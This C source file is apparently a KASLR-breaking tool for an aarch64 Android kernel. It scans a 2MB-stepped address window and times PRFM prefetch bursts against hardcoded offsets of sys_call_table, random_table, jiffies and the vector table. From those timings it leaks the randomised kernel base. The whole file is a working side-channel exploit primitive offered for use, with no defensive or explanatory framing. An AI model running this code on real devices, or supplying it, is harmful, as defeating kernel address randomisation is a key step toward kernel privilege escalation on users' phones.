// slide_window_scan.c — find the z3q image base inside the *real* KASLR
// window decoded from the shipped kaslr_early_init:
//   offset = BIT(36) + (seed & 0x1FFFE00000)   -> 2MB steps, 64GB..192GB
// so runtime _text = 0xffffff8008080000 + offset
//                  = [0xffffff9008080000, 0xffffffb007e80000].
// Anchors are link-offset pages the kernel touches every few ms; a PRFM
// burst times ~5 ticks when the translation is TLB-resident and ~14-22 when
// every prefetch walks. Read-only.
// Build: aarch64-linux-android33-clang -O2 -static -o slide_window_scan ...
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <sched.h>
#include <sys/syscall.h>

#define LINK        0xffffff8008080000ULL
#define LO          (LINK + 0x1000000000ULL)
#define HI          (LINK + 0x2fffe00000ULL)
#define STEP        0x200000ULL
#define SC          (LINK + 0x1980758ULL - LINK)   /* sys_call_table off */
#define SCT_OFF     0x1980758ULL
#define RT_OFF      0x2c4d890ULL                  /* random_table */
#define JF_OFF      0x2b87180ULL                  /* jiffies */
#define VEC_OFF     0x2000ULL

static inline uint64_t cntvct(void)
{
    uint64_t t;
    asm volatile("isb\nmrs %0, cntvct_el0" : "=r"(t));
    return t;
}
static inline void prfm(uint64_t va)
{
    asm volatile("prfm pldl1keep, [%0]" :: "r"(va) : "memory");
}
static uint64_t burst(uint64_t va)
{
    uint64_t t0 = cntvct();
    for (int i = 0; i < 64; i++)
        prfm(va);
    return cntvct() - t0;
}

int main(int argc, char **argv)
{
    int cpu = argc > 1 ? atoi(argv[1]) : 0;
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    if (sched_setaffinity(0, sizeof(set), &set) != 0)
        perror("affinity");
    int bfd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    printf("scan cpu=%d %016llx..%016llx\n", cpu,
           (unsigned long long)LO, (unsigned long long)HI);
    int hits = 0;
    for (uint64_t va = LO; va < HI; va += STEP) {
        char b[8];
        (void)syscall(SYS_getpid);
        (void)syscall(SYS_getpid);
        if (bfd >= 0)
            (void)pread(bfd, b, sizeof(b), 0);
        uint64_t t_sct = burst(va + SCT_OFF);
        uint64_t t_rt  = burst(va + RT_OFF);
        uint64_t t_jf  = burst(va + JF_OFF);
        uint64_t t_vec = burst(va + VEC_OFF);
        if (t_sct <= 9 && t_rt <= 9) {
            printf("HIT %016llx sct=%llu rt=%llu jf=%llu vec=%llu\n",
                   (unsigned long long)va, (unsigned long long)t_sct,
                   (unsigned long long)t_rt, (unsigned long long)t_jf,
                   (unsigned long long)t_vec);
            fflush(stdout);
            hits++;
        }
    }
    if (bfd >= 0)
        close(bfd);
    printf("done hits=%d\n", hits);
    return 0;
}
